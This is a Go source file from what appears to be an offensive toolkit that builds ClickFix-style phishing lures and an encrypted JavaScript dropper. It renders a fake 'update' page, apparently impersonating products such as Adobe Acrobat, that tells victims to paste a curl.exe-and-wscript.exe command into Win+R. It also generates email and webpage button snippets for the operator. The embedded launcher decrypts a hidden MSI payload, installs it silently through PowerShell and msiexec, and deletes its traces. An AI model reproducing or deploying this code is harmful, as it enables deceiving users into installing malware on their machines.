package kit

import (
	"crypto/aes"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"html"
	"path/filepath"
	"strings"

	"github.com/rockss111/singnedbuilder/internal/persona"
)

// Default editable JS Dropper button label (ADR-0008). It is plaintext
// Target-visible text and scanned by the forbidden-string gate.
const buttonLabel = "Continue"

// Operator-facing button snippet artifacts (not hosted server files).
const (
	buttonWebpageAFile = "button-webpage-a.html"
	buttonEmailAFile   = "button-email-a.html"
	buttonWebpageBFile = "button-webpage-b.html"
	buttonEmailBFile   = "button-email-b.html"
)

// dropperEnvelope is the self-describing AES-256-CBC envelope carried in the
// standalone JS Dropper (ADR-0007). ciphertext decrypts directly to the bytes
// of the pinned Payload's Encrypted copy; installCiphertext decrypts to the
// silent install command. Key and IV are build-time random material embedded
// in the file, so the Target needs no passphrase.
type dropperEnvelope struct {
	Cipher            string `json:"cipher"`
	Key               string `json:"key"`
	IV                string `json:"iv"`
	SHA256            string `json:"sha256"`
	Bytes             int    `json:"bytes"`
	Ciphertext        string `json:"ciphertext"`
	InstallCiphertext string `json:"installCiphertext"`
}

const (
	dropperCipher                     = "AES-256-CBC"
	dropperCiphertextJSONField        = "ciphertext"
	dropperInstallCiphertextJSONField = "installCiphertext"
)

// stripDropperCiphertextTokens blanks both AES-256-CBC ciphertext token values
// while preserving all surrounding plaintext (launcher, key/IV, expected hash,
// envelope metadata) for forbidden-string scanning.
func stripDropperCiphertextTokens(js string) string {
	s := js
	s = stripJSONStringFieldValue(s, dropperCiphertextJSONField)
	s = stripJSONStringFieldValue(s, dropperInstallCiphertextJSONField)
	return s
}

// stripJSONStringFieldValue removes the quoted string value of a JSON field
// (leaving its quotes and all other bytes verbatim).
func stripJSONStringFieldValue(s, field string) string {
	key := "\"" + field + "\""
	keyPos := strings.Index(s, key)
	if keyPos < 0 {
		return s
	}
	rest := s[keyPos+len(key):]
	colon := strings.Index(rest, ":")
	if colon < 0 {
		return s
	}
	afterColon := rest[colon+1:]
	quoteOff := strings.Index(afterColon, "\"")
	if quoteOff < 0 {
		return s
	}
	quoteOpen := keyPos + len(key) + colon + 1 + quoteOff
	closeOff := strings.Index(s[quoteOpen+1:], "\"")
	if closeOff < 0 {
		return s
	}
	quoteClose := quoteOpen + 1 + closeOff
	return s[:quoteOpen+1] + s[quoteClose:]
}

// dropperFileNames derives persona-named hosted names from the Persona
// installer file's stem (ADR-0008): the standalone JS Dropper and the hosted
// Continue ClickFix page. A custom .js installer keeps its hosted file, so
// the JS Dropper takes a collision-free -dropper stem; the Continue page
// derives from the installer stem (e.g. AdobeAcrobatUpdate.hta ->
// AdobeAcrobatUpdate.js and AdobeAcrobatUpdateContinue.html).
func dropperFileNames(pack *persona.Pack) (jsStem, jsName, continueName string) {
	stem := strings.TrimSuffix(pack.InstallerFile, filepath.Ext(pack.InstallerFile))
	jsStem = stem
	jsName = stem + ".js"
	if jsName == pack.InstallerFile { // a .js Persona installer keeps its hosted file
		jsStem = stem + "-dropper"
		jsName = jsStem + ".js"
	}
	continueName = stem + "Continue.html"
	return jsStem, jsName, continueName
}

// jsDropperArtifact builds the self-contained encrypted contents of the
// standalone JS Dropper for the derived collision-free jsStem: minimal
// plaintext launcher plus AES-256-CBC encrypted envelope carrying the pinned
// Payload bytes, expected SHA-256, byte count, and silent install command.
// No runtime payload fetch occurs.
func jsDropperArtifact(jsStem string, payload *pinnedPayload) (body string, err error) {
	key, err := randomBytes(32)
	if err != nil {
		return "", fmt.Errorf("generating JS Dropper key: %w", err)
	}
	iv, err := randomBytes(16)
	if err != nil {
		return "", fmt.Errorf("generating JS Dropper IV: %w", err)
	}

	payloadCT, err := aesCBCEncrypt(key, iv, payload.data)
	if err != nil {
		return "", fmt.Errorf("encrypting JS Dropper Payload copy: %w", err)
	}
	installCmd := dropperInstallCommand(filepath.Base(jsStem))
	commandCT, err := aesCBCEncrypt(key, iv, []byte(installCmd))
	if err != nil {
		return "", fmt.Errorf("encrypting JS Dropper install command: %w", err)
	}

	env := dropperEnvelope{
		Cipher:            dropperCipher,
		Key:               hexString(key),
		IV:                hexString(iv),
		SHA256:            payload.sha256,
		Bytes:             len(payload.data),
		Ciphertext:        base64.StdEncoding.EncodeToString(payloadCT),
		InstallCiphertext: base64.StdEncoding.EncodeToString(commandCT),
	}
	meta, err := json.MarshalIndent(env, "", "  ")
	if err != nil {
		return "", fmt.Errorf("encoding JS Dropper envelope: %w", err)
	}

	body = "// Standalone encrypted JS Dropper launcher.\n" +
		"// The envelope carries an AES-256-CBC Encrypted copy of the pinned Payload;\n" +
		"// ciphertext and installCiphertext are opaque ciphertext, exempt from the\n" +
		"// forbidden-string scan like the pinned Payload bytes.\n" +
		"var DROPPER_ENVELOPE = " + string(meta) + ";\n" +
		dropperLauncher
	return body, nil
}

// routeBCommand is the route-(b) ClickFix Install command: it fetches the
// hosted standalone JS Dropper with the battery-validated curl.exe fetcher,
// then starts it through Windows Script Host (wscript.exe, GUI subsystem) via
// cmd.exe /c so the chained fetch && run works from the Win+R Run dialog; the
// launcher cmd console stays open while the chain runs. No unvalidated
// downloader rides along.
func routeBCommand(base, jsName string) string {
	path := "%TEMP%\\" + jsName
	return `cmd.exe /c curl.exe -fsSL -o "` + path + `" "` + base + `/` + jsName +
		`" && wscript.exe "` + path + `"`
}

// continuePage renders the hosted persona-named Continue ClickFix page for
// route (b): its editable default Continue button copies routeBCommand and
// shows the Win+R paste instructions. The button label stays plaintext
// Target-visible text and is scanned for forbidden strings at the boundary.
func continuePage(pack *persona.Pack, command string) string {
	e := html.EscapeString
	return fmt.Sprintf(`<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>%s</title>
<style>
  body { font-family: "Segoe UI", sans-serif; margin: 40px auto; max-width: 640px; color: #222; }
  h1 { color: #b00; }
  .cmd { background: #f3f3f3; border: 1px solid #ccc; padding: 10px; font-family: Consolas, monospace;
         font-size: 13px; word-break: break-all; }
  button { margin-top: 10px; padding: 10px 18px; background: #b00; color: #fff; border: 0;
           border-radius: 4px; font-size: 15px; cursor: pointer; }
</style>
</head>
<body>
<h1>%s</h1>
<p>Finish updating %s by copying one command.</p>
<ol>
  <li>Click the button below to copy the update command.</li>
  <li>Press the Windows key and R together (Win+R), paste the command into the Run dialog, and press Enter.</li>
</ol>
<div class="cmd" id="cmd">%s</div>
<button type="button" onclick="copyCmd()">%s</button>
<p id="copied" hidden>Copied.</p>
<script>
function copyCmd() {
  var text = document.getElementById('cmd').textContent;
  if (navigator.clipboard && navigator.clipboard.writeText) {
    navigator.clipboard.writeText(text);
  } else {
    var ta = document.createElement('textarea');
    ta.value = text;
    document.body.appendChild(ta);
    ta.select();
    document.execCommand('copy');
    document.body.removeChild(ta);
  }
  document.getElementById('copied').hidden = false;
}
</script>
</body>
</html>
`, e(pack.DisplayName), e(pack.DisplayName), e(pack.DisplayName), e(command), e(buttonLabel))
}

// buttonAnchorStyle keeps each snippet's anchor visually shaped like a button
// with inline CSS: email clients strip <style> tags and scripts, so the
// email variants stay plain anchors carrying their own styling.
const buttonAnchorStyle = "display:inline-block;padding:10px 18px;background:#b00;color:#ffffff;" +
	"text-decoration:none;border-radius:4px;font-family:'Segoe UI',Arial,sans-serif;font-size:15px;"

// buttonSnippet renders a ready Operator-facing anchor button labeled with
// the editable default Continue string. It is HTML for a webpage/email body,
// never a hosted server file.
func buttonSnippet(url, note string) string {
	return "<!-- " + note + " -->\n" +
		`<a href="` + html.EscapeString(url) + `" style="` + buttonAnchorStyle + `">` +
		html.EscapeString(buttonLabel) + `</a>` + "\n"
}

func randomBytes(n int) ([]byte, error) {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return nil, err
	}
	return b, nil
}

func hexString(b []byte) string {
	const src = "0123456789abcdef"
	out := make([]byte, 0, len(b)*2)
	for _, v := range b {
		out = append(out, src[v>>4], src[v&0xf])
	}
	return string(out)
}

// aesCBCEncrypt encrypts plaintext with AES-256-CBC and PKCS#7 padding. The
// same build-time key/IV encrypt both the Payload copy and the install command.
func aesCBCEncrypt(key, iv, plaintext []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	if len(iv) != block.BlockSize() {
		return nil, fmt.Errorf("IV length %d, want %d", len(iv), block.BlockSize())
	}
	pad := block.BlockSize() - len(plaintext)%block.BlockSize()
	padded := make([]byte, 0, len(plaintext)+pad)
	padded = append(padded, plaintext...)
	for i := 0; i < pad; i++ {
		padded = append(padded, byte(pad))
	}
	out := make([]byte, len(padded))
	prev := iv
	for off := 0; off < len(padded); off += block.BlockSize() {
		input := make([]byte, block.BlockSize())
		for i := 0; i < block.BlockSize(); i++ {
			input[i] = padded[off+i] ^ prev[i]
		}
		block.Encrypt(out[off:off+block.BlockSize()], input)
		prev = out[off : off+block.BlockSize()]
	}
	return out, nil
}

// dropperInstallCommand is the silent install helper the launcher runs after
// the hash gate passes: it requests the one unavoidable UAC consent prompt
// explicitly (-Verb RunAs) and installs the decrypted temporary MSI silently
// with msiexec /quiet /norestart. It carries no payload fetch.
func dropperInstallCommand(stem string) string {
	quoted := strings.ReplaceAll(stem, "'", "''")
	return `powershell.exe -NoProfile -NonInteractive -Command "$a = @('/i', [IO.Path]::Combine($env:TEMP, '` + quoted + `.msi'), '/quiet', '/norestart'); $p = Start-Process msiexec -Verb RunAs -ArgumentList $a -Wait -PassThru; Exit $p.ExitCode"`
}

// dropperLauncher is the minimal plaintext launcher WSH needs to parse to
// start. It decrypts both envelope ciphertexts via embedded AES-256-CBC,
// verifies byte count and SHA-256 before writing the temporary MSI or starting
// any install, then launches the encrypted install command hidden and removes
// the temporary MSI after success or failure.
const dropperLauncher = `(function () {
  var E = DROPPER_ENVELOPE;
  var shell = new ActiveXObject("WScript.Shell");
  var fso = new ActiveXObject("Scripting.FileSystemObject");
  function abort() { WScript.Quit(1); }

  function gfMul(a, b) {
    var p = 0, i;
    for (i = 0; i < 8; i++) {
      if (b & 1) p ^= a;
      var hi = (a & 0x80) !== 0;
      a = (a << 1) & 0xff;
      if (hi) a ^= 0x1b;
      b >>= 1;
    }
    return p & 0xff;
  }
  function gfPow(a, e) {
    var r = 1;
    while (e > 0) {
      if (e & 1) r = gfMul(r, a);
      a = gfMul(a, a);
      e >>= 1;
    }
    return r & 0xff;
  }
  function rotl8(x, n) { return ((x << n) | (x >> (8 - n))) & 0xff; }
  var SBOX = [], INV_SBOX = [], MUL9 = [], MUL11 = [], MUL13 = [], MUL14 = [];
  (function () {
    var i, inv, x;
    for (i = 0; i < 256; i++) {
      inv = i === 0 ? 0 : gfPow(i, 254);
      x = inv;
      SBOX[i] = (inv ^ rotl8(x, 1) ^ rotl8(x, 2) ^ rotl8(x, 3) ^ rotl8(x, 4) ^ 0x63) & 0xff;
    }
    for (i = 0; i < 256; i++) INV_SBOX[SBOX[i]] = i;
    for (i = 0; i < 256; i++) {
      MUL9[i] = gfMul(i, 0x09);
      MUL11[i] = gfMul(i, 0x0b);
      MUL13[i] = gfMul(i, 0x0d);
      MUL14[i] = gfMul(i, 0x0e);
    }
  })();

  function expandKey(key) {
    var totalWords = 60, w = [], i, pi, p, tmp, t0, t1, t2, t3;
    var RCON = [1, 2, 4, 8, 16, 32, 64];
    for (i = 0; i < 8; i++) {
      w[4 * i] = key[4 * i] & 0xff;
      w[4 * i + 1] = key[4 * i + 1] & 0xff;
      w[4 * i + 2] = key[4 * i + 2] & 0xff;
      w[4 * i + 3] = key[4 * i + 3] & 0xff;
    }
    for (i = 8; i < totalWords; i++) {
      pi = 4 * (i - 1);
      t0 = w[pi]; t1 = w[pi + 1]; t2 = w[pi + 2]; t3 = w[pi + 3];
      if (i % 8 === 0) {
        tmp = t0;
        t0 = SBOX[t1] ^ RCON[(i / 8) - 1];
        t1 = SBOX[t2]; t2 = SBOX[t3]; t3 = SBOX[tmp];
      } else if (i % 8 === 4) {
        t0 = SBOX[t0]; t1 = SBOX[t1]; t2 = SBOX[t2]; t3 = SBOX[t3];
      }
      p = 4 * (i - 8);
      w[4 * i] = w[p] ^ t0;
      w[4 * i + 1] = w[p + 1] ^ t1;
      w[4 * i + 2] = w[p + 2] ^ t2;
      w[4 * i + 3] = w[p + 3] ^ t3;
    }
    return w;
  }
  function packWord(bytes, off) {
    return ((bytes[off] << 24) | (bytes[off + 1] << 16) | (bytes[off + 2] << 8) | bytes[off + 3]);
  }
  function invMixWord(word) {
    var a = (word >>> 24) & 255, b = (word >>> 16) & 255, cc = (word >>> 8) & 255, d = word & 255;
    return ((MUL14[a] ^ MUL11[b] ^ MUL13[cc] ^ MUL9[d]) << 24) |
           ((MUL9[a] ^ MUL14[b] ^ MUL11[cc] ^ MUL13[d]) << 16) |
           ((MUL13[a] ^ MUL9[b] ^ MUL14[cc] ^ MUL11[d]) << 8) |
           (MUL11[a] ^ MUL13[b] ^ MUL9[cc] ^ MUL14[d]);
  }
  var T0 = [], T1 = [], T2 = [], T3 = [];
  (function () {
    var i, x;
    for (i = 0; i < 256; i++) {
      x = INV_SBOX[i];
      T0[i] = ((MUL14[x] << 24) | (MUL9[x] << 16) | (MUL13[x] << 8) | MUL11[x]);
      T1[i] = ((MUL11[x] << 24) | (MUL14[x] << 16) | (MUL9[x] << 8) | MUL13[x]);
      T2[i] = ((MUL13[x] << 24) | (MUL11[x] << 16) | (MUL14[x] << 8) | MUL9[x]);
      T3[i] = ((MUL9[x] << 24) | (MUL13[x] << 16) | (MUL11[x] << 8) | MUL14[x]);
    }
  })();
  function decryptBlockInto(ct, off, dw, prevOff, iv) {
    var k14 = 56, r, o, n0, n1, n2, n3;
    var s0 = packWord(ct, off) ^ dw[k14];
    var s1 = packWord(ct, off + 4) ^ dw[k14 + 1];
    var s2 = packWord(ct, off + 8) ^ dw[k14 + 2];
    var s3 = packWord(ct, off + 12) ^ dw[k14 + 3];
    for (r = 13; r >= 1; r--) {
      o = 4 * r;
      n0 = T0[s0 >>> 24] ^ T1[(s3 >>> 16) & 255] ^ T2[(s2 >>> 8) & 255] ^ T3[s1 & 255] ^ dw[o];
      n1 = T0[s1 >>> 24] ^ T1[(s0 >>> 16) & 255] ^ T2[(s3 >>> 8) & 255] ^ T3[s2 & 255] ^ dw[o + 1];
      n2 = T0[s2 >>> 24] ^ T1[(s1 >>> 16) & 255] ^ T2[(s0 >>> 8) & 255] ^ T3[s3 & 255] ^ dw[o + 2];
      n3 = T0[s3 >>> 24] ^ T1[(s2 >>> 16) & 255] ^ T2[(s1 >>> 8) & 255] ^ T3[s0 & 255] ^ dw[o + 3];
      s0 = n0; s1 = n1; s2 = n2; s3 = n3;
    }
    var p0 = prevOff >= 0 ? ct[prevOff] : iv[0];
    var p1 = prevOff >= 0 ? ct[prevOff + 1] : iv[1];
    var p2 = prevOff >= 0 ? ct[prevOff + 2] : iv[2];
    var p3 = prevOff >= 0 ? ct[prevOff + 3] : iv[3];
    var p4 = prevOff >= 0 ? ct[prevOff + 4] : iv[4];
    var p5 = prevOff >= 0 ? ct[prevOff + 5] : iv[5];
    var p6 = prevOff >= 0 ? ct[prevOff + 6] : iv[6];
    var p7 = prevOff >= 0 ? ct[prevOff + 7] : iv[7];
    var p8 = prevOff >= 0 ? ct[prevOff + 8] : iv[8];
    var p9 = prevOff >= 0 ? ct[prevOff + 9] : iv[9];
    var p10 = prevOff >= 0 ? ct[prevOff + 10] : iv[10];
    var p11 = prevOff >= 0 ? ct[prevOff + 11] : iv[11];
    var p12 = prevOff >= 0 ? ct[prevOff + 12] : iv[12];
    var p13 = prevOff >= 0 ? ct[prevOff + 13] : iv[13];
    var p14 = prevOff >= 0 ? ct[prevOff + 14] : iv[14];
    var p15 = prevOff >= 0 ? ct[prevOff + 15] : iv[15];
    var k = dw[0];
    ct[off] = (INV_SBOX[s0 >>> 24] ^ ((k >>> 24) & 255) ^ p0) & 255;
    ct[off + 1] = (INV_SBOX[(s3 >>> 16) & 255] ^ ((k >>> 16) & 255) ^ p1) & 255;
    ct[off + 2] = (INV_SBOX[(s2 >>> 8) & 255] ^ ((k >>> 8) & 255) ^ p2) & 255;
    ct[off + 3] = (INV_SBOX[s1 & 255] ^ (k & 255) ^ p3) & 255;
    k = dw[1];
    ct[off + 4] = (INV_SBOX[s1 >>> 24] ^ ((k >>> 24) & 255) ^ p4) & 255;
    ct[off + 5] = (INV_SBOX[(s0 >>> 16) & 255] ^ ((k >>> 16) & 255) ^ p5) & 255;
    ct[off + 6] = (INV_SBOX[(s3 >>> 8) & 255] ^ ((k >>> 8) & 255) ^ p6) & 255;
    ct[off + 7] = (INV_SBOX[s2 & 255] ^ (k & 255) ^ p7) & 255;
    k = dw[2];
    ct[off + 8] = (INV_SBOX[s2 >>> 24] ^ ((k >>> 24) & 255) ^ p8) & 255;
    ct[off + 9] = (INV_SBOX[(s1 >>> 16) & 255] ^ ((k >>> 16) & 255) ^ p9) & 255;
    ct[off + 10] = (INV_SBOX[(s0 >>> 8) & 255] ^ ((k >>> 8) & 255) ^ p10) & 255;
    ct[off + 11] = (INV_SBOX[s3 & 255] ^ (k & 255) ^ p11) & 255;
    k = dw[3];
    ct[off + 12] = (INV_SBOX[s3 >>> 24] ^ ((k >>> 24) & 255) ^ p12) & 255;
    ct[off + 13] = (INV_SBOX[(s2 >>> 16) & 255] ^ ((k >>> 16) & 255) ^ p13) & 255;
    ct[off + 14] = (INV_SBOX[(s1 >>> 8) & 255] ^ ((k >>> 8) & 255) ^ p14) & 255;
    ct[off + 15] = (INV_SBOX[s0 & 255] ^ (k & 255) ^ p15) & 255;
  }
  function hexBytes(hex) {
    var out = [], i;
    for (i = 0; i < hex.length; i += 2) out.push(parseInt(hex.substr(i, 2), 16));
    return out;
  }
  function b64val(code) {
    if (code >= 65 && code <= 90) return code - 65;
    if (code >= 97 && code <= 122) return code - 97 + 26;
    if (code >= 48 && code <= 57) return code - 48 + 52;
    if (code === 43) return 62;
    if (code === 47) return 63;
    return -1;
  }
  function b64bytes(s) {
    // Strict base64: an invalid character returns [] so decrypt/hash abort.
    var out = [], i, c0, c1, v0, v1, v2, v3;
    for (i = 0; i < s.length; i += 4) {
      c0 = s.charCodeAt(i);
      if (c0 === 61) break;
      v0 = b64val(c0);
      if (v0 < 0) return [];
      c1 = s.charCodeAt(i + 1);
      if (c1 === 61) { out.push((v0 << 2) & 255); break; }
      v1 = b64val(c1); if (v1 < 0) return [];
      out.push(((v0 << 2) | (v1 >> 4)) & 255);
      c0 = s.charCodeAt(i + 2);
      if (c0 === 61) break;
      v2 = b64val(c0); if (v2 < 0) return [];
      out.push(((v1 << 4) & 255) | (v2 >> 2));
      c1 = s.charCodeAt(i + 3);
      if (c1 === 61) break;
      v3 = b64val(c1); if (v3 < 0) return [];
      out.push((((v2 & 3) << 6) | v3) & 255);
    }
    return out;
  }
  // aesCBCDecrypt decrypts ct in place (caller-owned temp ciphertext buffer).
  function aesCBCDecrypt(key, iv, ct) {
    if (ct.length === 0 || ct.length % 16 !== 0) return null;
    var kb = expandKey(key), dw = [], wi, off, i, round, raw;
    for (wi = 0; wi < 60; wi++) {
      raw = packWord(kb, 4 * wi);
      round = Math.floor(wi / 4);
      dw[wi] = (round >= 1 && round <= 13) ? invMixWord(raw) : raw;
    }
    for (off = ct.length - 16; off >= 0; off -= 16) {
      decryptBlockInto(ct, off, dw, off > 0 ? off - 16 : -1, iv);
    }
    var pad = ct[ct.length - 1];
    if (pad < 1 || pad > 16) return null;
    for (i = ct.length - pad; i < ct.length; i++) {
      if (ct[i] !== pad) return null;
    }
    ct.length -= pad;
    return ct;
  }

  function rotr(x, n) { return (x >>> n) | (x << (32 - n)); }
  var K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
  ];
  // sha256hex appends padding to the caller array in place and restores its
  // original length before returning, avoiding a second 13 MB copy under WSH.
  function sha256hex(bytes) {
    var msg = bytes, len = bytes.length, i, j, o;
    msg.push(0x80);
    while (msg.length % 64 !== 56) msg.push(0);
    var bitLen = len * 8;
    var hi = Math.floor(bitLen / 4294967296);
    var lo = bitLen % 4294967296;
    msg.push((hi >>> 24) & 255, (hi >>> 16) & 255, (hi >>> 8) & 255, hi & 255);
    msg.push((lo >>> 24) & 255, (lo >>> 16) & 255, (lo >>> 8) & 255, lo & 255);
    var H = [0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19];
    var w = new Array(64), a, b, c, d, e, f, g, h, t1, t2, s1, e1, ch, maj, e0;
    for (o = 0; o < msg.length; o += 64) {
      for (i = 0; i < 16; i++) {
        w[i] = ((msg[o + 4 * i] << 24) | (msg[o + 4 * i + 1] << 16) | (msg[o + 4 * i + 2] << 8) | msg[o + 4 * i + 3]) >>> 0;
      }
      for (i = 16; i < 64; i++) {
        s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
        e1 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
        w[i] = (s1 + w[i - 7] + e1 + w[i - 16]) >>> 0;
      }
      a = H[0]; b = H[1]; c = H[2]; d = H[3]; e = H[4]; f = H[5]; g = H[6]; h = H[7];
      for (i = 0; i < 64; i++) {
        ch = (e & f) ^ ((~e) & g);
        maj = (a & b) ^ (a & c) ^ (b & c);
        e1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
        e0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
        t1 = (h + e1 + ch + K[i] + w[i]) >>> 0;
        t2 = (e0 + maj) >>> 0;
        h = g; g = f; f = e; e = (d + t1) >>> 0;
        d = c; c = b; b = a; a = (t1 + t2) >>> 0;
      }
      H[0] = (H[0] + a) >>> 0; H[1] = (H[1] + b) >>> 0; H[2] = (H[2] + c) >>> 0; H[3] = (H[3] + d) >>> 0;
      H[4] = (H[4] + e) >>> 0; H[5] = (H[5] + f) >>> 0; H[6] = (H[6] + g) >>> 0; H[7] = (H[7] + h) >>> 0;
    }
    var hex = "", table = "0123456789abcdef";
    for (i = 0; i < 8; i++) {
      var val = H[i] >>> 0;
      for (j = 0; j < 4; j++) {
        var byteVal = (val >>> (24 - j * 8)) & 255;
        hex += table.charAt(byteVal >>> 4) + table.charAt(byteVal & 15);
      }
    }
    msg.length = len;
    return hex;
  }
  function bytesString(bytes) {
    var out = [], CH = 2048, i, j, part;
    for (i = 0; i < bytes.length; i += CH) {
      part = [];
      for (j = i; j < bytes.length && j < i + CH; j++) part.push(bytes[j]);
      out.push(String.fromCharCode.apply(null, part));
    }
    return out.join("");
  }
  function writeBytes(path, bytes) {
    // ADODB text stream with iso-8859-1 maps each decoded byte 0..255
    // directly to one file byte, so the temporary MSI stays byte-identical.
    var stream = new ActiveXObject("ADODB.Stream");
    stream.Type = 2; // adTypeText
    stream.Charset = "iso-8859-1";
    stream.Open();
    stream.WriteText(bytesString(bytes));
    stream.SaveToFile(path, 2);
    stream.Close();
  }

  var key = hexBytes(E.key), iv = hexBytes(E.iv);
  var payload = aesCBCDecrypt(key, iv, b64bytes(E.ciphertext));
  if (payload === null) abort();
  if (payload.length !== E.bytes) abort();
  if (sha256hex(payload) !== String(E.sha256).toLowerCase()) abort();
  var commandBytes = aesCBCDecrypt(key, iv, b64bytes(E.installCiphertext));
  if (commandBytes === null) abort();
  var command = bytesString(commandBytes);

  var tempName = String(WScript.ScriptName).replace(/\.js$/i, ".msi");
  if (tempName === String(WScript.ScriptName)) tempName = "update.msi";
  var tempDir = String(shell.ExpandEnvironmentStrings("%TEMP%"));
  var tempPath = fso.BuildPath(tempDir, tempName);
  var exitCode = 1;
  try {
    writeBytes(tempPath, payload);
    exitCode = shell.Run(command, 0, true);
  } catch (err) {
    exitCode = 1;
  }
  try {
    if (fso.FileExists(tempPath)) fso.DeleteFile(tempPath, true);
  } catch (ignored) {}
  WScript.Quit(exitCode);
})();`
